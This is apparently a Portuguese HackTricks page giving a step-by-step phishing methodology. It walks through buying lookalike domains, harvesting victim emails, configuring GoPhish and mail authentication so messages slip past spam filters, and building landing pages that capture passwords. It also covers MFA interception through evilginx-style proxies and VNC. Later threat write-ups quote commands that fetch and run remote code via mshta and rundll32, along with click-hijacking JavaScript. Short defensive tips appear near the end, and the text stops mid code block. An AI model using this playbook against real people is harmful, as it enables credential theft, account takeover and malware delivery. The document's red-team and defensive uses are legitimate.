# <span class="translation-source-anchor" id="phishing-methodology"></span>Metodologia de phishing

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="methodology"></span>Metodologia

1. Reconhecimento da vítima
   1. Selecione o **domínio da vítima**.
   2. Faça um reconhecimento básico da web, **procurando portais de login** usados pela vítima, e **decida** qual deles você vai **imitar**.
   3. Use algumas técnicas de **OSINT** para **encontrar endereços de e-mail**.
2. Prepare o ambiente
   1. **Compre o domínio** que você vai usar na avaliação de phishing
   2. **Configure os registros** relacionados ao serviço de e-mail (SPF, DMARC, DKIM, rDNS)
   3. Configure a VPS com **gophish**
3. Prepare a campanha
   1. Prepare o **modelo de e-mail**
   2. Prepare a **página da web** para roubar as credenciais
4. Inicie a campanha!

## <span class="translation-source-anchor" id="generate-similar-domain-names-or-buy-a-trusted-domain"></span>Gere nomes de domínio semelhantes ou compre um domínio confiável

### <span class="translation-source-anchor" id="domain-name-variation-techniques"></span>Técnicas de variação de nomes de domínio

- **Palavra-chave**: O nome de domínio **contém** uma **palavra-chave** importante do domínio original (por exemplo, zelster.com-management.com).<sup>[[1]](#references)</sup>
- **Subdomínio com hífen**: Troque o **ponto por um hífen** em um subdomínio (por exemplo, www-zelster.com).
- **Nova TLD**: O mesmo domínio usando uma **nova TLD** (por exemplo, zelster.org)
- **Homóglifo**: **Substitui** uma letra do nome de domínio por **letras visualmente semelhantes** (por exemplo, zelfser.com).


{{#ref}}
homograph-attacks.md
{{#endref}}
- **Transposição:** **Inverte a ordem de duas letras** no nome de domínio (por exemplo, zelsetr.com).
- **Singularização/Pluralização**: Adiciona ou remove “s” no final do nome de domínio (por exemplo, zeltsers.com).
- **Omissão**: **Remove uma** das letras do nome de domínio (por exemplo, zelser.com).
- **Repetição:** **Repete uma** das letras no nome de domínio (por exemplo, zeltsser.com).
- **Substituição**: como um homoglífo, mas menos discreta. Substitui uma das letras do nome de domínio, talvez por uma letra próxima da original no teclado (por exemplo, zektser.com).
- **Subdomínio**: introduz um **ponto** dentro do nome de domínio (por exemplo, ze.lster.com).
- **Inserção**: **insere uma letra** no nome de domínio (por exemplo, zerltser.com).
- **Ponto ausente**: acrescenta o TLD ao nome de domínio (por exemplo, zelstercom.com).

**Ferramentas automáticas**

- [**dnstwist**](https://github.com/elceef/dnstwist)
- [**urlcrazy**](https://github.com/urbanadventurer/urlcrazy)

**Sites**

- [https://dnstwist.it/](https://dnstwist.it)
- [https://dnstwister.report/](https://dnstwister.report)
- [https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/](https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/)

### <span class="translation-source-anchor" id="bitflipping"></span>Inversão de bits

Existe a **possibilidade de que alguns bits armazenados ou em transmissão sejam invertidos automaticamente** devido a vários fatores, como erupções solares, raios cósmicos ou erros de hardware.

Quando esse conceito é **aplicado a solicitações DNS**, é possível que o **domínio recebido pelo servidor DNS** não seja o mesmo que foi solicitado inicialmente.

Por exemplo, uma única alteração de bit no domínio "windows.com" pode transformá-lo em "windnws.com".

Os invasores podem **tirar proveito disso registrando vários domínios com bits invertidos** semelhantes ao domínio da vítima. A intenção deles é redirecionar usuários legítimos para a própria infraestrutura.

Para mais informações, leia [https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/).<sup>[[10]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="buy-a-trusted-domain"></span>Compre um domínio confiável

Você pode pesquisar em [https://www.expireddomains.net/](https://www.expireddomains.net) um domínio expirado que possa usar.\
Para garantir que o domínio expirado que você pretende comprar **já tenha um bom SEO** , você pode verificar como ele está categorizado em:

- [http://www.fortiguard.com/webfilter](http://www.fortiguard.com/webfilter)
- [https://urlfiltering.paloaltonetworks.com/query/](https://urlfiltering.paloaltonetworks.com/query/)

## <span class="translation-source-anchor" id="discovering-emails"></span>Descoberta de e-mails

- [https://github.com/laramies/theHarvester](https://github.com/laramies/theHarvester) (100% gratuito)
- [https://phonebook.cz/](https://phonebook.cz) (100% gratuito)
- [https://maildb.io/](https://maildb.io)
- [https://hunter.io/](https://hunter.io)
- [https://anymailfinder.com/](https://anymailfinder.com)

Para **descobrir mais** endereços de e-mail válidos ou **verificar os que** você já descobriu, você pode conferir se consegue fazer força bruta nos servidores SMTP da vítima. [Saiba aqui como verificar/descobrir endereços de e-mail](../../network-services-pentesting/pentesting-smtp/index.html#username-bruteforce-enumeration).\
Além disso, não se esqueça de que, se os usuários usam **algum portal da Web para acessar seus e-mails**, você pode verificar se ele está vulnerável a **ataques de força bruta contra nomes de usuário** e explorar a vulnerabilidade, se possível.

## <span class="translation-source-anchor" id="configuring-gophish"></span>Configurando o GoPhish

### <span class="translation-source-anchor" id="installation"></span>Instalação

Você pode baixá-lo em [https://github.com/gophish/gophish/releases/tag/v0.11.0](https://github.com/gophish/gophish/releases/tag/v0.11.0)

Baixe-o e descompacte-o dentro de `/opt/gophish` e execute `/opt/gophish/gophish`\
A saída fornecerá uma senha para o usuário administrador na porta 3333. Portanto, acesse essa porta e use essas credenciais para alterar a senha do administrador. Talvez seja necessário criar um túnel para essa porta até a máquina local:

```bash
ssh -L 3333:127.0.0.1:3333 <user>@<ip>
```

### <span class="translation-source-anchor" id="configuration"></span>Configuração

**Configuração do certificado TLS**

Antes desta etapa, você já deve ter **comprado o domínio** que vai usar, e ele deve estar **apontando** para o **endereço IP da VPS** na qual você está configurando o **gophish**.

```bash
DOMAIN="<domain>"
wget https://dl.eff.org/certbot-auto
chmod +x certbot-auto
sudo apt install snapd
sudo snap install core
sudo snap refresh core
sudo apt-get remove certbot
sudo snap install --classic certbot
sudo ln -s /snap/bin/certbot /usr/bin/certbot
certbot certonly --standalone -d "$DOMAIN"
mkdir /opt/gophish/ssl_keys
cp "/etc/letsencrypt/live/$DOMAIN/privkey.pem" /opt/gophish/ssl_keys/key.pem
cp "/etc/letsencrypt/live/$DOMAIN/fullchain.pem" /opt/gophish/ssl_keys/key.crt​
```

**Configuração de e-mail**

Comece a instalação: `apt-get install postfix`

Em seguida, adicione o domínio aos seguintes arquivos:

- `/etc/postfix/virtual_domains`
- `/etc/postfix/transport`
- `/etc/postfix/virtual_regexp`

Altere também estas variáveis em `/etc/postfix/main.cf`:

`myhostname = <domain>`\
`mydestination = $myhostname, <domain>, localhost.com, localhost`

Por fim, modifique os arquivos **`/etc/hostname`** e **`/etc/mailname`** para usar o nome do seu domínio e **reinicie sua VPS.**

Agora, crie um **registro DNS A** de `mail.<domain>` apontando para o **endereço IP** da VPS e um **registro DNS MX** apontando para `mail.<domain>`

Agora vamos testar o envio de um e-mail:

```bash
apt install mailutils
echo "This is the body of the email" | mail -s "This is the subject line" test@email.com
```

**Configuração do Gophish**

Interrompa a execução do gophish e vamos configurá-lo.\
Modifique `/opt/gophish/config.json` para que fique assim (observe o uso de https):

```bash
{
        "admin_server": {
                "listen_url": "127.0.0.1:3333",
                "use_tls": true,
                "cert_path": "gophish_admin.crt",
                "key_path": "gophish_admin.key"
        },
        "phish_server": {
                "listen_url": "0.0.0.0:443",
                "use_tls": true,
                "cert_path": "/opt/gophish/ssl_keys/key.crt",
                "key_path": "/opt/gophish/ssl_keys/key.pem"
        },
        "db_name": "sqlite3",
        "db_path": "gophish.db",
        "migrations_prefix": "db/db_",
        "contact_address": "",
        "logging": {
                "filename": "",
                "level": ""
        }
}
```

**Configurar o serviço do gophish**

Para criar o serviço do gophish, de modo que ele possa ser iniciado automaticamente e gerenciado como um serviço, você pode criar o arquivo `/etc/init.d/gophish` com o seguinte conteúdo:

```bash
#!/bin/bash
# /etc/init.d/gophish
# initialization file for stop/start of gophish application server
#
# chkconfig: - 64 36
# description: stops/starts gophish application server
# processname:gophish
# config:/opt/gophish/config.json
# From https://github.com/gophish/gophish/issues/586

# define script variables

processName=Gophish
process=gophish
appDirectory=/opt/gophish
logfile=/var/log/gophish/gophish.log
errfile=/var/log/gophish/gophish.error

start() {
    echo 'Starting '${processName}'...'
    cd ${appDirectory}
    nohup ./$process >>$logfile 2>>$errfile &
    sleep 1
}

stop() {
    echo 'Stopping '${processName}'...'
    pid=$(/bin/pidof ${process})
    kill ${pid}
    sleep 1
}

status() {
    pid=$(/bin/pidof ${process})
    if [["$pid" != ""| "$pid" != "" ]]; then
        echo ${processName}' is running...'
    else
        echo ${processName}' is not running...'
    fi
}

case $1 in
    start|stop|status) "$1" ;;
esac
```

Conclua a configuração do serviço e verifique-o executando:

```bash
mkdir /var/log/gophish
chmod +x /etc/init.d/gophish
update-rc.d gophish defaults
#Check the service
service gophish start
service gophish status
ss -l | grep "3333\|443"
service gophish stop
```

## <span class="translation-source-anchor" id="configuring-mail-server-and-domain"></span>Configurando o servidor de e-mail e o domínio

### <span class="translation-source-anchor" id="wait--be-legit"></span>Espere e aja legitimamente

Quanto mais antigo for um domínio, menor será a probabilidade de ele ser identificado como spam. Portanto, você deve esperar o máximo de tempo possível (pelo menos 1 semana) antes da avaliação de phishing. Além disso, se você colocar uma página sobre um setor de boa reputação, a reputação obtida será melhor.

Observe que, mesmo que seja necessário esperar uma semana, você pode terminar de configurar tudo agora.

### <span class="translation-source-anchor" id="configure-reverse-dns-rdns-record"></span>Configurar o registro DNS reverso (rDNS)

Defina um registro rDNS (PTR) que resolva o endereço IP da VPS para o nome de domínio.

### <span class="translation-source-anchor" id="sender-policy-framework-spf-record"></span>Registro Sender Policy Framework (SPF)

Você precisa **configurar um registro SPF para o novo domínio**. Se você não sabe o que é um registro SPF, [**leia esta página**](../../network-services-pentesting/pentesting-smtp/index.html#spf).

Você pode usar [https://www.spfwizard.net/](https://www.spfwizard.net) para gerar sua política SPF (use o IP da máquina VPS)

![Formulário do assistente de SPF para gerar um registro SPF para um domínio de phishing](<../../images/image (1037).png>)

Este é o conteúdo que deve ser definido em um registro TXT no domínio:

```bash
v=spf1 mx a ip4:ip.ip.ip.ip ?all
```

### <span class="translation-source-anchor" id="domain-based-message-authentication-reporting--conformance-dmarc-record"></span>Registro de Autenticação, Relatórios e Conformidade de Mensagens Baseado em Domínio (DMARC)

Você precisa **configurar um registro DMARC para o novo domínio**. Se você não sabe o que é um registro DMARC, [**leia esta página**](../../network-services-pentesting/pentesting-smtp/index.html#dmarc).

Você precisa criar um novo registro DNS TXT apontando para o nome de host `_dmarc.<domain>` com o seguinte conteúdo:

```bash
v=DMARC1; p=none
```

### <span class="translation-source-anchor" id="domainkeys-identified-mail-dkim"></span>E-mail identificado por DomainKeys (DKIM)

Você precisa **configurar o DKIM para o novo domínio**. Se você não sabe o que é um registro DKIM, [**leia esta página**](../../network-services-pentesting/pentesting-smtp/index.html#dkim).

Este tutorial se baseia em: [https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy).<sup>[[5]](#references)</sup>

> [!TIP]
> Você precisa concatenar os dois valores B64 gerados pela chave DKIM:
>
> ```
> v=DKIM1; h=sha256; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA0wPibdqPtzYk81njjQCrChIcHzxOp8a1wjbsoNtka2X9QXCZs+iXkvw++QsWDtdYu3q0Ofnr0Yd/TmG/Y2bBGoEgeE+YTUG2aEgw8Xx42NLJq2D1pB2lRQPW4IxefROnXu5HfKSm7dyzML1gZ1U0pR5X4IZCH0wOPhIq326QjxJZm79E1nTh3xj" "Y9N/Dt3+fVnIbMupzXE216TdFuifKM6Tl6O/axNsbswMS1TH812euno8xRpsdXJzFlB9q3VbMkVWig4P538mHolGzudEBg563vv66U8D7uuzGYxYT4WS8NVm3QBMg0QKPWZaKp+bADLkOSB9J2nUpk4Aj9KB5swIDAQAB
> ```

### <span class="translation-source-anchor" id="test-your-email-configuration-score"></span>Teste a pontuação da configuração do seu e-mail

Você pode fazer isso usando [https://www.mail-tester.com/](https://www.mail-tester.com)\
Basta acessar a página e enviar um e-mail para o endereço fornecido:

```bash
echo "This is the body of the email" | mail -s "This is the subject line" test-iimosa79z@srv1.mail-tester.com
```

Você também pode **verificar a configuração do seu e-mail** enviando um e-mail para `check-auth@verifier.port25.com` e **lendo a resposta** (para isso, você precisará **abrir** a porta **25** e ver a resposta no arquivo _/var/mail/root_ se você enviar o e-mail como root).\
Verifique se você passou em todos os testes:

```bash
==========================================================
Summary of Results
==========================================================
SPF check:          pass
DomainKeys check:   neutral
DKIM check:         pass
Sender-ID check:    pass
SpamAssassin check: ham
```

Você também pode enviar uma **mensagem para uma conta do Gmail sob seu controle** e verificar os **cabeçalhos do e-mail** na caixa de entrada do Gmail. `dkim=pass` deve estar presente no campo de cabeçalho `Authentication-Results`.

```
Authentication-Results: mx.google.com;
       spf=pass (google.com: domain of contact@example.com designates --- as permitted sender) smtp.mail=contact@example.com;
       dkim=pass header.i=@example.com;
```

### <span class="translation-source-anchor" id="removing-from-spamhouse-blacklist"></span>​Remoção da lista de bloqueio Spamhouse

A página [www.mail-tester.com](https://www.mail-tester.com) pode indicar se o seu domínio está sendo bloqueado pelo Spamhouse. Você pode solicitar a remoção do seu domínio/IP em: ​[https://www.spamhaus.org/lookup/](https://www.spamhaus.org/lookup/)

### <span class="translation-source-anchor" id="removing-from-microsoft-blacklist"></span>Remoção da lista de bloqueio da Microsoft

​​Você pode solicitar a remoção do seu domínio/IP em [https://sender.office.com/](https://sender.office.com).

## <span class="translation-source-anchor" id="create--launch-gophish-campaign"></span>Criar e lançar uma campanha do GoPhish

### <span class="translation-source-anchor" id="sending-profile"></span>Perfil de envio

- Defina um **nome para identificar** o perfil do remetente
- Decida de qual conta você vai enviar os e-mails de phishing. Sugestões: _noreply, suporte, central de atendimento, Salesforce..._
- Você pode deixar o nome de usuário e a senha em branco, mas certifique-se de marcar a opção Ignore Certificate Errors

![Criar e iniciar uma campanha do GoPhish - Perfil de envio: você pode deixar o nome de usuário e a senha em branco, mas certifique-se de marcar a opção Ignore Certificate Errors](<../../images/image (253) (1) (2) (1) (1) (2) (2) (3) (3) (5) (3) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (10) (15) (2).png>)

> [!TIP]
> Recomenda-se usar a funcionalidade "**Enviar e-mail de teste**" para verificar se tudo está funcionando.\
> Recomendo **enviar os e-mails de teste para endereços de e-mail temporários de 10 minutos** para evitar entrar em listas de bloqueio durante os testes.

### <span class="translation-source-anchor" id="email-template"></span>Modelo de e-mail

- Defina um **nome para identificar** o modelo
- Em seguida, escreva um **assunto** (nada estranho, apenas algo que você esperaria ler em um e-mail comum)
- Certifique-se de marcar "**Adicionar imagem de rastreamento**"
- Escreva o **modelo de e-mail** (você pode usar variáveis como no exemplo a seguir):

```html
<html>
<head>
    <title></title>
</head>
<body>
<p class="MsoNormal"><span style="font-size:10.0pt;font-family:&quot;Verdana&quot;,sans-serif;color:black">Dear {{.FirstName}} {{.LastName}},</span></p>
<br />
Note: We require all user to login an a very suspicios page before the end of the week, thanks!<br />
<br />
Regards,</span></p>

WRITE HERE SOME SIGNATURE OF SOMEONE FROM THE COMPANY

<p>{{.Tracker}}</p>
</body>
</html>
```

Observe que **para aumentar a credibilidade do e-mail**, recomenda-se usar uma assinatura de algum e-mail do cliente. Sugestões:

- Envie um e-mail para um **endereço inexistente** e verifique se a resposta contém alguma assinatura.
- Procure **e-mails públicos** , como info@ex.com, press@ex.com ou public@ex.com, envie um e-mail e aguarde a resposta.
- Tente entrar em contato com algum e-mail **válido que tenha sido descoberto** e aguarde a resposta

![Perfil de envio - Modelo de e-mail: tente entrar em contato com algum e-mail válido que tenha sido descoberto e aguarde a resposta](<../../images/image (80).png>)

> [!TIP]
> O modelo de e-mail também permite **anexar arquivos para envio**. Se você também quiser roubar desafios NTLM usando arquivos ou documentos especialmente elaborados, [leia esta página](../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md).

### <span class="translation-source-anchor" id="landing-page"></span>Página de destino

- Escreva um **nome**
- **Escreva o código HTML** da página da web. Observe que você pode **importar** páginas da web.
- Marque **Capturar dados enviados** e **Capturar senhas**
- Defina um **redirecionamento**

![Modelo de e-mail - Página de destino: marque Capturar dados enviados e Capturar senhas](<../../images/image (826).png>)

> [!TIP]
> Geralmente, você precisará modificar o código HTML da página e fazer alguns testes localmente (talvez usando um servidor Apache) **até gostar dos resultados.** Em seguida, escreva esse código HTML na caixa.\
> Observe que, se precisar **usar recursos estáticos** no HTML (talvez algumas páginas CSS e JS), você pode salvá-los em _**/opt/gophish/static/endpoint**_ e então acessá-los em _**/static/\<filename>**_

> [!TIP]
> Para o redirecionamento, você pode **redirecionar os usuários para a página principal legítima** da vítima ou, por exemplo, redirecioná-los para _/static/migration.html_ , exibir uma **roda de carregamento (**[**https://loading.io/**](https://loading.io)**) por 5 segundos e, em seguida, indicar que o processo foi concluído com sucesso**.

### <span class="translation-source-anchor" id="users--groups"></span>Usuários e grupos

- Definir um nome
- **Importe os dados** (observe que, para usar o modelo do exemplo, você precisa do nome, sobrenome e endereço de e-mail de cada usuário)

![Página de destino - Usuários e grupos: importe os dados (observe que, para usar o modelo do exemplo, você precisa do nome, sobrenome e endereço de e-mail de cada usuário)](<../../images/image (163).png>)

### <span class="translation-source-anchor" id="campaign"></span>Campanha

Por fim, crie uma campanha selecionando um nome, o modelo de e-mail, a página de destino, a URL, o perfil de envio e o grupo. Observe que a URL será o link enviado às vítimas

Observe que o **perfil de envio permite enviar um e-mail de teste para ver como ficará o e-mail de phishing final**:

![Usuários e grupos - Campanha: observe que o perfil de envio permite enviar um e-mail de teste para ver como ficará o e-mail de phishing final](<../../images/image (192).png>)

Quando tudo estiver pronto, basta iniciar a campanha!

## <span class="translation-source-anchor" id="website-cloning"></span>Clonagem de sites

Se, por qualquer motivo, você quiser clonar o site, consulte a página a seguir:


{{#ref}}
clone-a-website.md
{{#endref}}

## <span class="translation-source-anchor" id="c2-gated-certificate-repair-lure-on-a-compromised-site"></span>Isca de reparo de certificado controlada por C2 em um site comprometido

JavaScript injetado em um site legítimo pode restringir uma isca de watering hole a visitantes do Windows e ao host pretendido, e então consultar um endpoint do operador antes de substituir a página. Em um fluxo observado, `GET /image-check?t=<datetime>` permitia que o servidor selecionasse visitantes por IP e geolocalização: **HTTP 200 mantinha a página real**, enquanto a ausência de resposta fazia com que um aviso falso de certificado do Chrome, localizado, a substituísse. Trata-se de uma troca de página no lado do cliente, não de um erro de TLS do navegador; o ramo de C2 indisponível é a isca, portanto uma verificação malsucedida não deixa a página intacta.<sup>[[16]](#references)</sup>

O botão **Instalar certificado** do aviso enviava `POST /report-url` com JSON contendo `window.location.href` e iniciava o download de um MSI. O instalador ainda exigia que o usuário o executasse. Após a execução, o backdoor enviava `/register-ip`; em visitas posteriores a esse host, o servidor poderia então retornar a resposta da página normal. As três solicitações distinguem a seleção de visitantes, um clique e a execução; o download, por si só, não comprova que o instalador foi executado.<sup>[[16]](#references)</sup>

## <span class="translation-source-anchor" id="backdoored-documents--files"></span>Documentos e arquivos com backdoor

Em algumas avaliações de phishing (principalmente para equipes vermelhas), você também vai querer **enviar arquivos que contenham algum tipo de backdoor** (talvez um C2 ou simplesmente algo que acione uma autenticação).\
Confira a página a seguir para ver alguns exemplos:


{{#ref}}
phishing-documents.md
{{#endref}}

## <span class="translation-source-anchor" id="phishing-mfa"></span>Phishing de MFA

### Via proxy MitM

O ataque anterior é bastante engenhoso, pois você falsifica um site real e coleta as informações inseridas pelo usuário. Infelizmente, se o usuário não inseriu a senha correta ou se o aplicativo que você falsificou estiver configurado com 2FA, **essas informações não permitirão que você se passe pelo usuário enganado**.

É aqui que ferramentas como [**evilginx2**](https://github.com/kgretzky/evilginx2), [**CredSniper**](https://github.com/ustayready/CredSniper) e [**muraena**](https://github.com/muraenateam/muraena) são úteis. Esta ferramenta permite gerar um ataque semelhante a um MitM. Basicamente, o ataque funciona da seguinte maneira:

1. Você **falsifica o formulário de login** da página real.
2. O usuário **envia** suas **credenciais** para sua página falsa, e a ferramenta as envia para a página real, **verificando se as credenciais funcionam**.
3. Se a conta estiver configurada com **2FA**, a página MitM solicitará o código e, assim que o **usuário o inserir** , a ferramenta o enviará para a página real.
4. Depois que o usuário for autenticado, você (como atacante) terá **capturado as credenciais, o código 2FA, o cookie e todas as informações** de cada interação durante a execução do ataque MitM pela ferramenta.

### <span class="translation-source-anchor" id="via-vnc"></span>Por VNC

E se, em vez de **enviar a vítima para uma página maliciosa** com a mesma aparência da original, você a direcionasse para uma **sessão VNC com um navegador conectado à página real**? Você poderá ver o que ela faz, roubar a senha, o MFA usado, os cookies...\
Você pode fazer isso com o [**EvilnVNC**](https://github.com/JoelGMSec/EvilnoVNC).<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="detecting-the-detection"></span>Detectando a detecção

Obviamente, uma das melhores maneiras de saber se você foi descoberto é **procurar seu domínio em listas de bloqueio**. Se ele aparecer na lista, de alguma forma seu domínio foi identificado como suspeito.\
Uma maneira fácil de verificar se seu domínio aparece em alguma lista de bloqueio é usar [https://malwareworld.com/](https://malwareworld.com)

No entanto, há outras maneiras de saber se a vítima está **procurando ativamente atividades de phishing suspeitas em circulação** , conforme explicado em:


{{#ref}}
detecting-phising.md
{{#endref}}

Você pode **comprar um domínio com um nome muito parecido** com o domínio da vítima **e/ou gerar um certificado** para um **subdomínio** de um domínio sob seu controle **que contenha** a **palavra-chave** do domínio da vítima. Se a **vítima** realizar qualquer tipo de **interação DNS ou HTTP** com eles, você saberá que **ela está procurando ativamente** domínios suspeitos e precisará agir com muita discrição.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="evaluate-the-phishing"></span>Avaliar o phishing

Use o [**Phishious** ](https://github.com/Rices/Phishious)para avaliar se seu e-mail vai parar na pasta de spam ou se será bloqueado ou terá sucesso.

## <span class="translation-source-anchor" id="high-touch-identity-compromise-help-desk-mfa-reset"></span>Comprometimento de identidade de alto contato (redefinição de MFA pelo suporte técnico)

Grupos de intrusão modernos estão cada vez mais deixando de lado as iscas por e-mail e **mirando diretamente o fluxo de trabalho do suporte técnico/recuperação de identidade** para contornar o MFA.  O ataque é totalmente do tipo "living-off-the-land": assim que o operador obtém credenciais válidas, ele se movimenta usando ferramentas administrativas integradas – não é necessário malware.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="attack-flow"></span>Fluxo do ataque
1. Reconhecimento da vítima 
   * Coletar informações pessoais e corporativas do LinkedIn, de vazamentos de dados, do GitHub público etc.  
   * Identificar identidades de alto valor (executivos, TI, finanças) e mapear o **processo exato do suporte técnico** para redefinir senhas/MFA.
2. Engenharia social em tempo real  
   * Ligar, entrar em contato pelo Teams ou conversar com o suporte técnico, fingindo ser o alvo (muitas vezes usando **identificação de chamadas falsificada** ou **voz clonada**).  
   * Fornecer os dados pessoais identificáveis (PII) coletados anteriormente para passar pela verificação baseada em conhecimento.  
   * Convencer o atendente a **redefinir o segredo do MFA** ou realizar uma **troca de SIM** em um número de celular registrado.
3. Ações imediatas após o acesso (≤60 min em casos reais)  
   * Estabelecer uma presença por meio de qualquer portal SSO da Web.  
   * Enumerar o AD/AzureAD usando ferramentas integradas (sem descarregar binários):
     ```powershell
     # list directory groups & privileged roles
     Get-ADGroup -Filter * -Properties Members | ?{$_.Members -match $env:USERNAME}

     # AzureAD / Graph – list directory roles
     Get-MgDirectoryRole | ft DisplayName,Id

     # Enumerate devices the account can login to
     Get-MgUserRegisteredDevice -UserId <user@corp.local>
     ```
   * Movimentação lateral com **WMI**, **PsExec** ou agentes **RMM** legítimos já permitidos no ambiente.

### <span class="translation-source-anchor" id="detection--mitigation"></span>Detecção e mitigação
* Trate a recuperação de identidade pelo suporte técnico como uma **operação privilegiada** – exija autenticação reforçada e aprovação do gerente.
* Implemente regras de **Detecção e Resposta a Ameaças à Identidade (ITDR)** / **UEBA** que gerem alertas sobre:  
  * Método de MFA alterado + autenticação de um novo dispositivo / localização geográfica.  
  * Elevação imediata do mesmo principal (usuário → administrador).  
* Grave as chamadas ao suporte técnico e exija um **retorno de chamada para um número já cadastrado** antes de qualquer redefinição.
* Implemente **Acesso Just-in-Time (JIT) / Acesso Privilegiado** para que contas recém-redefinidas **não** herdem automaticamente tokens de alto privilégio.

---

## <span class="translation-source-anchor" id="at-scale-deception--seo-poisoning--clickfix-campaigns"></span>Engano em larga escala – envenenamento de SEO e campanhas “ClickFix”
Grupos criminosos comuns compensam o custo de operações direcionadas com ataques em massa que transformam **mecanismos de busca e redes de anúncios em canais de distribuição**.<sup>[[6]](#references)</sup>

1. O **envenenamento de SEO / malvertising** leva um resultado falso, como `chromium-update[.]site`, ao topo dos anúncios de pesquisa.
2. A vítima baixa um pequeno **carregador de primeiro estágio** (geralmente JS/HTA/ISO). Exemplos observados pela Unit 42:
   * `RedLine stealer`
   * `Lumma stealer`
   * `Lampion Trojan`
3. O carregador exfiltra cookies do navegador e bancos de dados de credenciais e, em seguida, baixa um **carregador silencioso** que decide – *em tempo real* – se deve implantar:
   * RAT (por exemplo, AsyncRAT, RustDesk)
   * ransomware / limpador de dados
   * componente de persistência (chave Run do registro + tarefa agendada)

### <span class="translation-source-anchor" id="hardening-tips"></span>Dicas de proteção
* Bloqueie domínios recém-registrados e aplique **filtragem avançada de DNS / URL** também aos *anúncios de pesquisa* , além do e-mail.
* Restrinja a instalação de software a pacotes MSI assinados / da Store e bloqueie a execução de `HTA`, `ISO` e `VBS` por política.
* Monitore processos filhos de navegadores que abrem instaladores:
  ```yaml
  - parent_image: /Program Files/Google/Chrome/*
    and child_image: *\\*.exe
  ```
* Procure LOLBins frequentemente abusados por carregadores de primeiro estágio (por exemplo, `regsvr32`, `curl`, `mshta`).

### <span class="translation-source-anchor" id="download-button-click-hijacking-with-tds-handoff"></span>Sequestro do clique no botão de download com redirecionamento via TDS
Alguns portais falsos de software mantêm o `href` de download visível apontando para a URL **real** de lançamento do GitHub, mas sequestram a **primeira** interação do usuário em JavaScript e, em vez disso, direcionam a vítima para uma cadeia de **Sistema de Distribuição de Tráfego (TDS)** .<sup>[[9]](#references)</sup>

```javascript
const cachedOpen = window.open;
document.addEventListener(isChromeDesktop() ? "mousedown" : "click", (e) => {
  if (!isEligibleClick(e.target)) return;
  cachedOpen(generateRuntimeURL({referrer: location.href, userDestination: extractClickedLink(e.target)}));
  e.stopImmediatePropagation();
  e.preventDefault();
}, true);
```

Características principais:
- O hook geralmente é executado na **fase de captura** (`true`) em `document`, então é acionado antes dos manipuladores do site.
- O Chrome costuma usar `mousedown` em vez de `click` para manter o redirecionamento vinculado a um **gesto do usuário** válido e melhorar a evasão dos bloqueadores de pop-ups.
- Algumas variantes pré-abrem `about:blank` ou sintetizam cliques `<a target="_blank">` e só depois atribuem a URL do TDS.
- Os limites do lado do navegador costumam ficar em `localStorage`, então o **primeiro clique** pode levar ao malware, enquanto atualizações/repetições acabam usando o link visível aparentemente inofensivo.
- O TDS pode filtrar por referenciador, domínio de entrada, localização geográfica, impressão digital do navegador/dispositivo, verificações de VPN/datacenter, contexto do clique e contadores por sessão, tornando não determinísticos os replays dos analistas.

Ideias para os defensores:
- Compare o **href** `href` com o destino de navegação **real** gerado no momento do clique.
- Procure manipuladores `document.addEventListener(..., true)` que chamem `preventDefault()` e `stopImmediatePropagation()` em torno de `window.open`, `about:blank` ou cliques sintéticos em âncoras.
- Trate conjuntos de domínios de download de software recém-registrados que carregam todos o mesmo estágio de CloudFront/JS como um padrão de envenenamento de SEO/TDS de alto sinal.

### <span class="translation-source-anchor" id="clickfix-from-fake-verification-pages--archive-looking-lolbas-fetches"></span>ClickFix em páginas falsas de verificação + downloads do LOLBAS com aparência de arquivo compactado
Alguns ramos do TDS terminam em uma página falsa de verificação (no estilo Cloudflare/IUAM) que instrui a vítima a executar um binário confiável do Windows, como:<sup>[[9]](#references)</sup>

```cmd
C:\Windows\SysWOW64\mshta.exe https://example[.]com/navy.7z
```

Notes:
- `mshta.exe` executa o **HTA/VBScript no início da resposta**, mesmo que a URL finja ser um arquivo `.7z`; os dados de arquivo compactado anexados podem ser apenas uma isca.
- Os estágios seguintes costumam continuar mentindo sobre o tipo de arquivo (`.rtf` para PowerShell, `.asar` para Python, ZIPs com binários preenchidos) e depois passam para **mapeamento manual de PE / execução na memória**.
- Se você estiver respondendo a uma dessas cadeias, preserve **rede + memória desde a primeira execução bem-sucedida**: replays posteriores podem mostrar apenas um caminho benigno de instalador/SFX ou falhar porque a liberação do payload/chave estava vinculada à sessão TDS original.

### <span class="translation-source-anchor" id="clickfix-dll-delivery-tradecraft-fake-cert-update"></span>Técnica de entrega de DLL via ClickFix (atualização falsa do CERT)
* Isca: comunicado clonado de um CERT nacional com um botão **Atualizar** que exibe instruções passo a passo de “correção”. As vítimas são instruídas a executar um arquivo em lote que baixa uma DLL e a executa via `rundll32`.<sup>[[12]](#references)</sup>
* Cadeia típica de arquivo em lote observada:
  ```cmd
  echo powershell -Command "Invoke-WebRequest -Uri 'https://example[.]org/notepad2.dll' -OutFile '%TEMP%\notepad2.dll'"
  echo timeout /t 10
  echo rundll32.exe "%TEMP%\notepad2.dll",notepad
  ```
  * `Invoke-WebRequest` salva o payload em `%TEMP%`; uma breve pausa oculta a oscilação da rede e, em seguida, `rundll32` chama o ponto de entrada exportado (`notepad`).
* A DLL envia sinais de identificação do host e consulta o C2 a cada poucos minutos. As tarefas remotas chegam como **PowerShell codificado em base64** , executado ocultamente e com desvio da política:
  ```powershell
